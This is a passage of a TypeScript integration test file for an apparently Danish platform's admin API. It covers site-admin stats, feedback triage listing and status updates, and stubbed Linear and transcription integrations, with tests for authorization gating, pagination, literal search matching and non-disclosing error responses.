  it("counts no group bot: not its account, membership, posts or comments (OSO-711)", async () => {
    const before = (await get("/api/v1/admin/stats", siteAdmin)).json().data;

    const bot = await createUser({ name: "Stat-bot", isBot: true });
    await createMembership(bot.id, group.id, { role: "member" });
    await createPost({ groupId: group.id, authorId: bot.id, bodyRaw: "Bot-opslag" });
    for (const bodyRaw of ["Bot-svar", "Bot-svar igen"]) {
      await createPost({ groupId: group.id, authorId: bot.id, bodyRaw, parentId: statPostId });
    }

    const after = (await get("/api/v1/admin/stats", siteAdmin)).json().data;
    expect(after).toEqual(before);
  });

  /**
   * THE HEADLINE, RULING O-20. Before the narrowing this was a 500 out of
   * `app_assert_platform_admin()`, on a route whose guard had already let the
   * caller through.
   */
  it("refuses a SITE MODERATOR with 403, not a 500 and not a 200", async () => {
    const res = await get("/api/v1/admin/stats", siteModerator);
    expect(res.statusCode).toBe(403);
    expect(res.json().error.code).toBe("forbidden");
  });

  /**
   * D11, READ FROM THE OTHER END: the capability a client draws the admin
   * dashboard from is `GET /me`'s `can.administerSite`, and it must be TRUE
   * exactly when this route answers 200.
   *
   * TWO OF THE THREE PRINCIPALS ARE PINNED HERE. The third — a SITE MODERATOR
   * — is the one that is wrong at the time of writing: `buildMe()` computes
   * `user.admin || user.moderator`, so a moderator is told `true` and gets the
   * 403 asserted just above. `src/routes/v1/session.ts` belongs to another
   * domain this batch, so the one-line fix (`administerSite:
   * canAdministerSite(user)`, importing the predicate this route already uses
   * from modules/discovery/capabilities.ts) and the moderator row of this
   * assertion travel together in that domain's handoff. Everything on THIS
   * side of the line is correct without it: `requireSiteAdmin` is the first
   * act of all six `/admin/*` handlers and asks `canAdministerSite`, so a
   * moderator is refused whether or not the capability ever stops lying.
   */
  it("agrees with GET /me's can.administerSite, in both directions", async () => {
    for (const [user, expected] of [
      [siteAdmin, true],
      [reporter, false],
    ] as const) {
      const me = await get("/api/v1/me", user);
      expect(me.statusCode).toBe(200);
      const stats = await get("/api/v1/admin/stats", user);
      expect(me.json().data.can.administerSite).toBe(expected);
      expect(stats.statusCode).toBe(expected ? 200 : 403);
    }
  });

  it("refuses a plain user with 403 and anonymous with 401", async () => {
    expect((await get("/api/v1/admin/stats", reporter)).statusCode).toBe(403);
    expect((await get("/api/v1/admin/stats")).statusCode).toBe(401);
  });

  it("declares the aggregate carve-out and the internal tier in the document", async () => {
    const doc = await get("/api/v1/openapi.json");
    const operation = doc.json().paths["/admin/stats"].get;
    // §1.9 requires BOTH halves: the wire field above, and the extension an
    // auditor can grep for without running anything.
    expect(operation["x-theta-aggregate-scope"]).toBe("administrative");
    expect(operation["x-theta-tier"]).toBe("internal");
    expect(operation["x-theta-visibility"]).toBe("staff");
  });
});

// #126 — GET /admin/feedbacks (ported for real — ruling O-20b)

describe("GET /api/v1/admin/feedbacks", () => {
  it("shows the device a member chose to send along, and null when they did not", async () => {
    const shared = await seedFeedback({
      userId: reporter.id,
      message: "Med enhed",
      createdAt: "2026-05-02 08:00:00+00",
      clientInfo: "Safari 18 · iOS",
    });
    const unshared = await seedFeedback({
      userId: reporter.id,
      message: "Uden enhed",
      createdAt: "2026-05-02 08:01:00+00",
    });
    const res = await get("/api/v1/admin/feedbacks?limit=50&q=enhed", siteAdmin);
    expect(res.statusCode).toBe(200);
    const byId = new Map(res.json().data.map((f: { id: number; clientInfo: string | null }) => [f.id, f.clientInfo]));
    expect(byId.get(shared)).toBe("Safari 18 · iOS");
    expect(byId.get(unshared)).toBeNull();
  });

  it("pages newest-first on (createdAt, id) through a single millisecond", async () => {
    const ids = [
      await seedFeedback({
        userId: reporter.id,
        message: "Ældst",
        createdAt: "2026-05-01 08:00:00.123400+00",
      }),
      await seedFeedback({
        userId: reporter.id,
        message: "Midt",
        createdAt: "2026-05-01 08:00:00.123500+00",
      }),
      await seedFeedback({
        userId: reporter.id,
        message: "Nyest",
        createdAt: "2026-05-01 08:00:00.123600+00",
      }),
    ];

    const first = await get(
      "/api/v1/admin/feedbacks?limit=2&q=%C3%A6ldst",
      siteAdmin,
    );
    expect(first.statusCode).toBe(200);
    expect(first.json().data.map((f: { id: number }) => f.id)).toEqual([ids[0]]);

    const all = await get("/api/v1/admin/feedbacks?limit=2", siteAdmin);
    const page1 = all.json().data.map((f: { id: number }) => f.id);
    expect(all.json().page.hasMore).toBe(true);
    // §1.3: no `total`, no `per_page`, no `counts{}` — all three were on the
    // legacy body and none of them survives a cursor.
    expect(all.json().page).not.toHaveProperty("total");
    expect(all.json()).not.toHaveProperty("counts");

    const page2 = await get(
      `/api/v1/admin/feedbacks?limit=2&cursor=${encodeURIComponent(
        all.json().page.nextCursor,
      )}`,
      siteAdmin,
    );
    const page2Ids = page2.json().data.map((f: { id: number }) => f.id);
    expect(new Set([...page1, ...page2Ids]).size).toBe(page1.length + page2Ids.length);
    // The three microsecond-separated rows must all appear across the walk.
    const walked: number[] = [];
    let cursor: string | null = null;
    for (let i = 0; i < 50; i += 1) {
      const url = `/api/v1/admin/feedbacks?limit=2${
        cursor ? `&cursor=${encodeURIComponent(cursor)}` : ""
      }`;
      const page = await get(url, siteAdmin);
      walked.push(...page.json().data.map((f: { id: number }) => f.id));
      cursor = page.json().page.nextCursor;
      if (!cursor) break;
    }
    for (const id of ids) expect(walked).toContain(id);
    expect(new Set(walked).size).toBe(walked.length);
  });

  it("filters on status, on the Linear link and on free text", async () => {
    const solved = await seedFeedback({
      userId: reporter.id,
      message: "Er løst",
      createdAt: "2026-05-02 08:00:00.000000+00",
      status: "solved",
    });
    const linked = await seedFeedback({
      userId: reporter.id,
      message: "Har en sag",
      createdAt: "2026-05-02 08:00:01.000000+00",
      linearIssueIdentifier: "THE-1",
    });

    const byStatus = await get("/api/v1/admin/feedbacks?status=solved", siteAdmin);
    expect(byStatus.json().data.map((f: { id: number }) => f.id)).toContain(solved);
    expect(
      byStatus.json().data.every((f: { status: string }) => f.status === "solved"),
    ).toBe(true);

    const withIssue = await get(
      "/api/v1/admin/feedbacks?hasLinearIssue=true",
      siteAdmin,
    );
    expect(withIssue.json().data.map((f: { id: number }) => f.id)).toEqual([linked]);

    const withoutIssue = await get(
      "/api/v1/admin/feedbacks?hasLinearIssue=false",
      siteAdmin,
    );
    expect(withoutIssue.json().data.map((f: { id: number }) => f.id)).not.toContain(
      linked,
    );

    const byText = await get("/api/v1/admin/feedbacks?q=Har%20en%20sag", siteAdmin);
    expect(byText.json().data.map((f: { id: number }) => f.id)).toEqual([linked]);
  });

  /**
   * `ESCAPE '\\'` INSIDE A TEMPLATE LITERAL IS `ESCAPE ''`. In a JavaScript
   * template literal `\\'` is the escape sequence for `'`, so the fragment
   * `src/data/discovery.ts` emitted was `ESCAPE ''` — which Postgres accepts
   * and reads as "escaping is DISABLED". `escapeLike()`'s backslashes then
   * became literal characters and `_` went back to being a wildcard, so a
   * search for an identifier answered 200 with an empty page for a row that
   * exists. Verified in psql on the two forms:
   *
   *   'bug in linear_issue sync' ILIKE '%linear\\_issue%' ESCAPE ''   -> f
   *   'bug in linear_issue sync' ILIKE '%linear\\_issue%' ESCAPE '\\'  -> t
   *
   * The clause is gone rather than corrected: backslash is Postgres' DEFAULT
   * LIKE escape, which is what the `searchGroups`/`searchRanked` arms have
   * always relied on, so writing it out was only ever a way to get it wrong.
   */
  it("treats `_` and `%` in a search term as literal characters, not wildcards", async () => {
    const identifier = await seedFeedback({
      userId: reporter.id,
      message: "bug in linear_issue sync",
      createdAt: "2026-05-03 08:00:00.000000+00",
    });
    const decoy = await seedFeedback({
      userId: reporter.id,
      message: "bug in linearXissue sync",
      createdAt: "2026-05-03 08:00:01.000000+00",
    });

    const hit = await get("/api/v1/admin/feedbacks?q=linear_issue", siteAdmin);
    const ids = hit.json().data.map((f: { id: number }) => f.id);
    expect(ids).toContain(identifier);
    // `_` is a LITERAL here, so the row that only matches it as a wildcard
    // must not come back.
    expect(ids).not.toContain(decoy);

    // `%` likewise: a term of one percent sign matches the rows that CONTAIN
    // one, which is none of them — not every row on the platform.
    const percent = await get("/api/v1/admin/feedbacks?q=%25", siteAdmin);
    expect(percent.json().data).toEqual([]);
  });

  it("refuses a cursor minted under a different filter set", async () => {
    const page = await get("/api/v1/admin/feedbacks?limit=1", siteAdmin);
    const cursor = page.json().page.nextCursor as string;
    const crossed = await get(
      `/api/v1/admin/feedbacks?limit=1&status=open&cursor=${encodeURIComponent(cursor)}`,
      siteAdmin,
    );
    expect(crossed.statusCode).toBe(400);
    expect(crossed.json().error.code).toBe("cursorMismatch");
  });

  /**
   * COMPLETENESS AUDIT §2 — AN /api/v1 RESPONSE MUST NOT CARRY `/theta/media`
   * This assertion used to read `expect(fresh.imageUrls).toEqual([
   * "/theta/media/" + image])`, and it PASSED, which is the point: the
   * serializer built v1 attachment URLs with the LEGACY `mediaUrl()`, so every
   * triage row pointed at a prefix §4.1 Step 4 deletes. A contract whose URLs
   * die when the legacy surface does is not a contract; it is a countdown, and
   * a test that pinned the countdown was helping.
   *
   * THE TIER IS THE SECOND HALF AND IT IS NOT COSMETIC. A feedback attachment
   * is the archetype of an upload whose reference is NOT a group:
   * `referencedAndVisible` (src/data/media.ts) enumerates avatars, post
   * attachments, covers, emojis, events, documents and DM attachments, and
   * `feedbacks.voice_upload_id` is in NONE of them. So `publicTierSet` returns
   * nothing for it, the URL is SIGNED, and — asserted below — it actually
   * serves. Deriving the tier from anything else would have guessed "public"
   * for somebody's screenshot of their own private group.
   */
  it("renders attachments as SIGNED /api/v1 media URLs, and falls back for migrated rows", async () => {
    const image = await seedStoredUpload({ userId: reporter.id });
    const created = await send("POST", "/api/v1/feedback", reporter, {
      message: "Med billede til triage",
      imageUploadIds: [image],
    });
    const newId = created.json().data.id;

    const legacyId = await seedFeedback({
      userId: reporter.id,
      message: "Fra før 0019",
      createdAt: "2026-05-03 08:00:00.000000+00",
      voiceUrl: "/uploads/gammel.m4a",
      imageUrls: ["/uploads/gammel.png"],
    });

    const res = await get("/api/v1/admin/feedbacks?limit=100", siteAdmin);
    const rows = res.json().data as {
      id: number;
      imageUrls: string[];
      voiceUrl: string | null;
    }[];

    const fresh = rows.find((r) => r.id === newId)!;
    expect(fresh.imageUrls).toHaveLength(1);
    const url = fresh.imageUrls[0]!;
    expect(url.startsWith(`/api/v1/media/${image}/full?`)).toBe(true);
    // PROTECTED tier: `?exp=&sig=`, because nothing in the visibility
    // predicate references a feedback upload.
    expect(url).toMatch(/[?&]exp=\d+/);
    expect(url).toMatch(/[?&]sig=k[0-9]+\.[A-Za-z0-9_-]+/);

    // …and the signature is real: the address the contract published fetches.
    // `mediaUrlV1` already carries the `/api/v1` prefix, so this is the exact
    // string a client would follow.
    const bytes = await app.inject({ method: "GET", url });
    expect(bytes.statusCode).toBe(200);

    // The same address WITHOUT its signature is a 404, never a 403 — the
    // response must not confirm that an upload exists at that id.
    const naked = await app.inject({
      method: "GET",
      url: `/api/v1/media/${image}/full`,
    });
    expect(naked.statusCode).toBe(404);

    const migrated = rows.find((r) => r.id === legacyId)!;
    expect(migrated.imageUrls).toEqual(["/uploads/gammel.png"]);
    expect(migrated.voiceUrl).toBe("/uploads/gammel.m4a");
  });

  /**
   * THE WHOLE REPRESENTATION, not one field: §2's finding was that ONE call
   * site of an eleven-call-site rule had been fixed. A row with both kinds of
   * attachment is serialized and the entire JSON is searched for the prefix,
   * so a field added later that reaches for `mediaUrl()` fails here.
   */
  it("emits no /theta/ address anywhere in an AdminFeedback", async () => {
    const voice = await seedStoredUpload({ userId: reporter.id });
    const image = await seedStoredUpload({ userId: reporter.id });
    const created = await send("POST", "/api/v1/feedback", reporter, {
      message: "Alt muligt vedhæftet",
      voiceUploadId: voice,
      imageUploadIds: [image],
    });
    const id = created.json().data.id as number;

    const res = await get("/api/v1/admin/feedbacks?limit=100", siteAdmin);
    const row = (res.json().data as { id: number }[]).find((r) => r.id === id)!;
    expect(JSON.stringify(row)).not.toContain("/theta/");
    // The reference is what produced them, so both fields moved together.
    expect(JSON.stringify(row)).toContain(`/api/v1/media/${voice}/full`);
    expect(JSON.stringify(row)).toContain(`/api/v1/media/${image}/full`);
  });

  it("carries the author, their email and a can block with one member", async () => {
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Hvem skrev det",
      createdAt: "2026-05-04 08:00:00.000000+00",
    });
    const res = await get("/api/v1/admin/feedbacks?q=Hvem%20skrev%20det", siteAdmin);
    const row = res.json().data.find((f: { id: number }) => f.id === id);

    expect(row.submittedBy.id).toBe(reporter.id);
    expect(row.submittedBy).not.toHaveProperty("username");
    // Admin-gated, `internal`-tier data. It appears nowhere else in the
    // contract, which is why this is a separate schema from the receipt.
    expect(row.submittedByEmail).toBe(reporter.email);
    expect(row.repliedBy).toBeNull();
    /**
     * D11: EXACTLY THE OPERATIONS THAT ACT ON THIS ROW, no more and no fewer.
     * It read `{setStatus: true}` while the four integrations answered 501 —
     * "may I?" has no meaningful answer for an operation that is not built.
     * They are built (audit §3), so they each have one, and the correspondence
     * in both directions is asserted in "the four feedback integrations"
     * below. `toEqual` and not `toMatchObject`: a fifth member appearing here
     * would be a capability nobody enforces.
     */
    expect(row.can).toEqual({
      setStatus: true,
      // No Linear key, no transcription service and no mail in the test env,
      // so all three are false — and the routes refuse, which is the half of
      // the correspondence that catches an advertised-but-unenforced action.
      createLinearIssue: false,
      transcribe: false,
      reply: false,
      linkLinearIssue: false,
    });
  });

  it("keeps a submission whose author has been erased", async () => {
    const orphan = await seedFeedback({
      userId: null,
      message: "Forfatteren er slettet",
      createdAt: "2026-05-05 08:00:00.000000+00",
    });
    const res = await get(
      "/api/v1/admin/feedbacks?q=Forfatteren%20er%20slettet",
      siteAdmin,
    );
    const row = res.json().data.find((f: { id: number }) => f.id === orphan);
    // `user_id` is ON DELETE SET NULL, and the free-text filter LEFT-joins, so
    // an inner join would silently hide exactly the rows nobody is left to ask
    // about.
    expect(row).toBeTruthy();
    expect(row.submittedBy).toBeNull();
    expect(row.submittedByEmail).toBeNull();
  });

  it("refuses a site moderator, a plain user and anonymous", async () => {
    expect((await get("/api/v1/admin/feedbacks", siteModerator)).statusCode).toBe(403);
    expect((await get("/api/v1/admin/feedbacks", reporter)).statusCode).toBe(403);
    expect((await get("/api/v1/admin/feedbacks")).statusCode).toBe(401);
  });

  it("refuses an unknown query parameter and an unknown status", async () => {
    expect((await get("/api/v1/admin/feedbacks?statuss=open", siteAdmin)).statusCode).toBe(400);
    expect((await get("/api/v1/admin/feedbacks?status=nyt", siteAdmin)).statusCode).toBe(400);
  });
});

// #126 — PATCH /admin/feedbacks/{id}

describe("PATCH /api/v1/admin/feedbacks/{id}", () => {
  it("sets the status and returns the updated row", async () => {
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Skal løses",
      createdAt: "2026-06-01 08:00:00.000000+00",
    });

    const res = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
      status: "solved",
    });
    expect(res.statusCode).toBe(200);
    expect(res.json().data.status).toBe("solved");

    const rows = await admin<{ status: string }[]>`
      SELECT status FROM feedbacks WHERE id = ${id}`;
    expect(rows[0]!.status).toBe("solved");
  });

  it("accepts an empty body as a no-op (§1.7)", async () => {
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Uændret",
      createdAt: "2026-06-02 08:00:00.000000+00",
      status: "ignored",
    });
    const res = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {});
    expect(res.statusCode).toBe(200);
    expect(res.json().data.status).toBe("ignored");
  });

  /**
   * The ordering, and what the framework actually does with it.
   *
   * The legacy handler validated the body INSIDE the transaction, after the
   * admin gate, so a non-admin sending nonsense got 403 rather than
   * `422 Ugyldig status`. That ordering cannot be reproduced exactly here and
   * it does not need to be: Fastify runs SCHEMA VALIDATION BEFORE `preHandler`
   * and therefore before both the `staff` guard and `requireSiteAdmin`, so a
   * malformed body is refused before any authorization code executes.
   *
   * That is not an oracle, and this test is what says so: the 422 for a
   * malformed body is BYTE-IDENTICAL for a platform admin and for a stranger,
   * so it discloses nothing about the caller's rights or the row's existence —
   * the body vocabulary is published in `openapi.json` anyway. What must NOT
   * differ by caller is the answer to a WELL-FORMED request, and that is
   * asserted below: 403 for a non-admin, 401 for anonymous, and the row
   * untouched by either.
   */
  it("answers a well-formed request from a non-admin with 403, and changes nothing", async () => {
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Rækkefølge",
      createdAt: "2026-06-03 08:00:00.000000+00",
    });

    for (const user of [siteModerator, reporter]) {
      const res = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, user, {
        status: "solved",
      });
      expect(res.statusCode).toBe(403);
      expect(res.json().error.code).toBe("forbidden");
    }

    const anon = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, null, {
      status: "solved",
    });
    expect(anon.statusCode).toBe(401);

    const rows = await admin<{ status: string }[]>`
      SELECT status FROM feedbacks WHERE id = ${id}`;
    expect(rows[0]!.status).toBe("open");
  });

  it("refuses a malformed body identically for an admin and for a stranger", async () => {
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Samme svar",
      createdAt: "2026-06-05 08:00:00.000000+00",
    });

    const strip = (body: string) =>
      body.replace(/"requestId":"[^"]*"/, '"requestId":"*"');

    const asAdmin = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
      status: "noget-vroevl",
    });
    const asStranger = await send("PATCH", `/api/v1/admin/feedbacks/${id}`, reporter, {
      status: "noget-vroevl",
    });

    expect(asAdmin.statusCode).toBe(422);
    expect(asStranger.statusCode).toBe(422);
    // The framework refuses both before any authorization code runs, and the
    // two answers are the same bytes — so the refusal is not an oracle.
    expect(strip(asStranger.body)).toBe(strip(asAdmin.body));

    // …and the same is true for an id that does not exist.
    const missing = await send(
      "PATCH",
      "/api/v1/admin/feedbacks/987654321",
      reporter,
      { status: "noget-vroevl" },
    );
    expect(strip(missing.body)).toBe(strip(asAdmin.body));
  });

  it("refuses an unknown status and an unknown field", async () => {
    const id = await seedFeedback({
      userId: reporter.id,
      message: "Ugyldig",
      createdAt: "2026-06-04 08:00:00.000000+00",
    });
    expect(
      (
        await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
          status: "afvist",
        })
      ).statusCode,
    ).toBe(422);
    expect(
      (
        await send("PATCH", `/api/v1/admin/feedbacks/${id}`, siteAdmin, {
          replyBody: "Hej",
        })
      ).statusCode,
    ).toBe(422);
  });

  it("404s a feedback that does not exist, for an admin", async () => {
    const res = await send("PATCH", "/api/v1/admin/feedbacks/987654321", siteAdmin, {
      status: "solved",
    });
    expect(res.statusCode).toBe(404);
  });
});

// #126 — THE FOUR OUTBOUND INTEGRATIONS, BUILT (audit §3, ruling O-20c)

/**
 * WHAT THIS SECTION IS FOR
 * These four answered `501` and Step 4 deletes the working legacy handlers
 * behind them in one commit. They are real now, and "real" is only true if the
 * FAILURE paths are proved as hard as the happy ones — every one of them
 * reaches OUT, and every upstream has its own way of giving way.
 *
 * NOTHING HERE TOUCHES THE NETWORK OR SENDS MAIL. Linear, the transcription
 * service and the audio transcoder are installed through the same seams `src/`
 * uses (`setLinearClient`, `setTranscriptionClient`, `setAudioTranscoder`), and
 * mail goes to a `RecordingQueue` through the real outbox — the same seam
 * production uses, not a parallel one. The upload STORE is real: a missing
 * object is a real missing object.
 *
 * Every seam is process-global and the whole suite runs in one fork, so each
 * block clears what it installed in `afterEach`.
 */

const LINEAR_ISSUE: LinearIssue = {
  id: "uuid-1",
  identifier: "OSO-42",
  url: "https://linear.app/oso/issue/OSO-42",
};

function stubLinear(overrides: Partial<LinearClient> = {}): void {
  const issueState: LinearClient["issueState"] = overrides.issueState ?? (async () => null);
  setLinearClient({
    configured: true,
    createIssue: async () => LINEAR_ISSUE,
    uploadFile: async () => null,
    issueState,
    // The batched read, answered from the same per-issue stub: an issue the
    // stub cannot read is left out, as Linear's own answer would leave it.
    issueStates: async (identifiers) => {
      const states = new Map<string, string | null>();
      for (const identifier of identifiers) {
        const issue = await issueState(identifier);
        if (issue) states.set(identifier, issue.stateType);
      }
      return states;
    },
    findIssue: async () => null,
    createComment: async () => "comment-1",
    ...overrides,
  });
}

/** A feedback with real bytes behind its attachments, made through the API. */
async function submitFeedback(input: {
  message?: string;
  voice?: boolean;
  images?: number;
  clientInfo?: string;
}): Promise<{ id: number; voiceUploadId: number | null; imageUploadIds: number[] }> {
  const voiceUploadId = input.voice
    ? await seedStoredUpload({
        userId: reporter.id,
        extension: "webm",
        contentType: "audio/webm",
        filename: "memo.webm",
        bytes: Buffer.from("ikke-rigtig-lyd", "utf8"),
      })
    : null;
  const imageUploadIds: number[] = [];
  for (let n = 0; n < (input.images ?? 0); n += 1) {
    imageUploadIds.push(
      await seedStoredUpload({ userId: reporter.id, filename: `skaerm-${n}.png` }),
    );
  }

  const res = await send("POST", "/api/v1/feedback", reporter, {
    message: input.message ?? "Noget at rette",
    ...(voiceUploadId == null ? {} : { voiceUploadId }),
    ...(imageUploadIds.length === 0 ? {} : { imageUploadIds }),
    ...(input.clientInfo == null ? {} : { clientInfo: input.clientInfo }),
  });
  expect(res.statusCode).toBe(201);
  return { id: res.json().data.id as number, voiceUploadId, imageUploadIds };
}

async function feedbackRow(id: number) {
  const rows = await admin<
    {
      status: string;
      linear_issue_identifier: string | null;
      linear_issue_url: string | null;
      transcript: string | null;
      transcribed_at: Date | null;
      replied_at: Date | null;
      reply_subject: string | null;
      replied_by_id: string | null;
    }[]
  >`SELECT status, linear_issue_identifier, linear_issue_url, transcript,
           transcribed_at, replied_at, reply_subject, replied_by_id
      FROM feedbacks WHERE id = ${id}`;
  return rows[0]!;
}

/** `requestId` is the only thing that legitimately differs between two answers. */
const strip = (body: string) => body.replace(/"requestId":"[^"]*"/, '"requestId":"*"');

// The gate, on all four, before anything else

/**
 * THE TRIAGERS' OWN FEEDBACK SKIPS THE INBOX — `modules/feedback/direct-to-linear.ts`.
 * No row, a `null` receipt id, and a Linear issue filed after the 201 with the
 * voice memo's transcript in it. When Linear refuses, the ordinary row is
 * written after all, so nothing is lost.
 */
describe("POST /api/v1/feedback from a direct-to-Linear submitter", () => {
  let created: { title: string; description: string }[];

  async function rowCount(userId: number): Promise<number> {
    const rows = await admin<{ n: string }[]>`
      SELECT count(*)::text AS n FROM feedbacks WHERE user_id = ${userId}`;
    return Number(rows[0]!.n);
  }

  beforeEach(() => {
    created = [];
    process.env.THETA_FEEDBACK_DIRECT_TO_LINEAR_USER_IDS = `1,${reporter.id}`;
    resetConfig();
    stubLinear({
      createIssue: async (input) => {
        created.push(input);
        return LINEAR_ISSUE;
      },
    });
    setTranscriptionClient({ configured: true, transcribe: async () => "sagt i memoen" });
    setAudioTranscoder({ toWav: async (data: Buffer) => data });
  });

  afterEach(async () => {
    await settleDirectFilings();
    process.env.THETA_FEEDBACK_DIRECT_TO_LINEAR_USER_IDS = "";
    resetConfig();
    setLinearClient(null);
    setTranscriptionClient(null);
    setAudioTranscoder(null);
  });

  it("files a Linear issue with the transcript and writes no row", async () => {
    const before = await rowCount(reporter.id);
    const voiceUploadId = await seedStoredUpload({
      userId: reporter.id,
      extension: "webm",
      contentType: "audio/webm",
      filename: "memo.webm",
      bytes: Buffer.from("ikke-rigtig-lyd", "utf8"),
    });

    const res = await send("POST", "/api/v1/feedback", reporter, {
      message: "Direkte til Linear",
      voiceUploadId,
    });
    expect(res.statusCode).toBe(201);
    expect(res.json().data.id).toBeNull();
    expect(res.json().data.voiceUploadId).toBe(voiceUploadId);

    await settleDirectFilings();
    expect(created).toHaveLength(1);
    expect(created[0]!.title).toBe("Feedback fra Rapportør");
    expect(created[0]!.description).toContain("Direkte til Linear");
    expect(created[0]!.description).toContain("sagt i memoen");
    expect(await rowCount(reporter.id)).toBe(before);
  });

  it("files once on a replay under the same key", async () => {
    const key = randomUUID();
    const body = { message: "To gange samme nøgle" };
    const first = await send("POST", "/api/v1/feedback", reporter, body, { idempotencyKey: key });
    await settleDirectFilings();
    const second = await send("POST", "/api/v1/feedback", reporter, body, { idempotencyKey: key });
    await settleDirectFilings();

    expect(first.statusCode).toBe(201);
    expect(second.statusCode).toBe(201);
    expect(second.json().meta?.idempotentReplay).toBe(true);
    expect(created).toHaveLength(1);
  });

  it("writes the ordinary row when Linear refuses", async () => {
    stubLinear({
      createIssue: async () => {
        throw new LinearError("nede");
      },
    });
    const before = await rowCount(reporter.id);

    const res = await send("POST", "/api/v1/feedback", reporter, { message: "Linear er nede" });
    expect(res.statusCode).toBe(201);
    await settleDirectFilings();

    const rows = await admin<{ message: string }[]>`
      SELECT message FROM feedbacks WHERE user_id = ${reporter.id}
       ORDER BY created_at DESC LIMIT 1`;
    expect(await rowCount(reporter.id)).toBe(before + 1);
    expect(rows[0]!.message).toBe("Linear er nede");
  });

  it("still files without a transcript when transcription fails", async () => {
    setTranscriptionClient({
      configured: true,
      transcribe: async () => {
        throw new TranscriptionError("nede");
      },
    });
    const voiceUploadId = await seedStoredUpload({
      userId: reporter.id,
      extension: "webm",
      contentType: "audio/webm",
      filename: "memo.webm",
      bytes: Buffer.from("ikke-rigtig-lyd", "utf8"),
    });

    await send("POST", "/api/v1/feedback", reporter, { voiceUploadId });
    await settleDirectFilings();
    expect(created).toHaveLength(1);
    expect(created[0]!.description).not.toContain("Transskribering");
  });

  it("uses the inbox as usual when Linear is not configured", async () => {
    setLinearClient(null);
    const res = await send("POST", "/api/v1/feedback", reporter, { message: "Ingen Linear" });
    expect(res.statusCode).toBe(201);
    expect(typeof res.json().data.id).toBe("number");
  });

  it("leaves everybody else's feedback in the inbox", async () => {
    const res = await send("POST", "/api/v1/feedback", otherUser, { message: "Til indbakken" });
    expect(res.statusCode).toBe(201);
    expect(typeof res.json().data.id).toBe("number");
    await settleDirectFilings();
    expect(created).toHaveLength(0);
  });
});

describe("the four integrations: the gate runs before the state", () => {
  afterEach(() => {
    setLinearClient(null);
    setTranscriptionClient(null);
    setAudioTranscoder(null);
  });

  /** Well-formed for its route, so a refusal is the GATE and not validation. */
  const routes = (id: number): [string, Record<string, unknown>][] => [
    ["/api/v1/admin/feedbacks/sync-linear", {}],
    [`/api/v1/admin/feedbacks/${id}/linear-issue`, {}],
    [`/api/v1/admin/feedbacks/${id}/transcribe`, {}],
    [
      `/api/v1/admin/feedbacks/${id}/reply`,
      { subject: "Tak for din feedback", body: "Vi kigger på det." },
    ],
  ];

  it("refuses a site moderator, a plain user and anonymous", async () => {
    // Everything configured, so nothing below can pass for a 4xx that the
    // integration would have produced anyway.
    stubLinear();
    setTranscriptionClient({ configured: true, transcribe: async () => "tekst" });

    const id = await seedFeedback({
      userId: reporter.id,
      message: "Integration",
      createdAt: "2026-07-01 08:00:00.000000+00",
    });

    for (const [url, payload] of routes(id)) {
      const moderator = await send("POST", url, siteModerator, payload);
      expect(moderator.statusCode).toBe(403);
      expect(moderator.json().error.code).toBe("forbidden");

      const plain = await send("POST", url, reporter, payload);
      expect(plain.statusCode).toBe(403);

      expect((await send("POST", url, null, payload)).statusCode).toBe(401);
    }
  });

  /**
   * THE 403/404 SPLIT IS NOT AN ENUMERATION ORACLE
   * `requireSiteAdmin` is the FIRST statement of every handler, before the row
   * is read. So a non-admin gets the SAME BYTES for a feedback that exists and
   * for one that does not — otherwise the pair of answers is a probe that maps
   * which ids are real, which is a bug this port has already shipped once
   * (§0.2). The admin's own 404 for the missing id is asserted alongside, so
   * the test would also fail if the gate started answering 404 for everyone.
   *
   * BOTH KINDS OF NON-ADMIN, because they are refused by different things and
   * only one of them reaches the handler at all: a plain member is stopped by
   * the route's `staff` DECLARATION in `preHandler`, while a site MODERATOR
   * passes that and is stopped by `requireSiteAdmin` inside. The moderator is
   * the one this rule is actually about — the test above is what fails if the
   * gate moves after the row read (the moderator starts getting 404s, because
   * `feedbacks_read` hides the row from them and the RLS backstop answers
   * where the authorization decision should have).
   */
  it("answers a non-admin identically for a real id and an invented one", async () => {
    stubLinear();
    setTranscriptionClient({ configured: true, transcribe: async () => "tekst" });

    const real = await seedFeedback({
      userId: reporter.id,
      message: "Findes",
      createdAt: "2026-07-02 08:00:00.000000+00",
    });

    const invented = routes(987654321);
    for (const [index, [url, payload]] of routes(real).entries()) {
      if (url.endsWith("sync-linear")) continue; // no id to invent
      /**
       * The invented URL is BUILT, never derived by substring surgery on the
       * real one: `"/api/v1/admin/feedbacks/1/reply".replace("1", …)` rewrites
       * the `v1` in the prefix, which takes the request out of the `/api/v1`
       * scope and gets it refused by the LEGACY csrf hook — a green assertion
       * about a route that was never reached.
       */
      const missing = invented[index]![0];

      for (const principal of [siteModerator, reporter]) {
        const onReal = await send("POST", url, principal, payload);
        const onMissing = await send("POST", missing, principal, payload);
        expect(onReal.statusCode).toBe(403);
        expect(strip(onMissing.body)).toBe(strip(onReal.body));
      }

      // …and the person who IS entitled gets the honest 404.
      const asAdmin = await send("POST", missing, siteAdmin, payload);
      expect(asAdmin.statusCode).toBe(404);
    }
  });
});

describe("POST /api/v1/admin/feedbacks/{id}/linear-issue", () => {
  afterEach(() => setLinearClient(null));

  it("422s when this deployment has no Linear key, and writes nothing", async () => {
    // No stub and no env: `currentLinearClient()` is the UNCONFIGURED one.
    const { id } = await submitFeedback({ message: "Uden Linear" });
    const res = await send("POST", `/api/v1/admin/feedbacks/${id}/linear-issue`, siteAdmin);

    expect(res.statusCode).toBe(422);
    // NOT `notImplemented`: 501 says nobody built it, which would be a
    // statement about the contract. This is a statement about one host.
    expect(res.json().error.code).toBe("integrationNotConfigured");
    expect((await feedbackRow(id)).linear_issue_identifier).toBeNull();
  });

  it("creates the issue, records it, and answers the updated row", async () => {
    let title = "";
    let description = "";
    stubLinear({
      createIssue: async (input) => {
        title = input.title;
        description = input.description;
        return LINEAR_ISSUE;
      },
    });

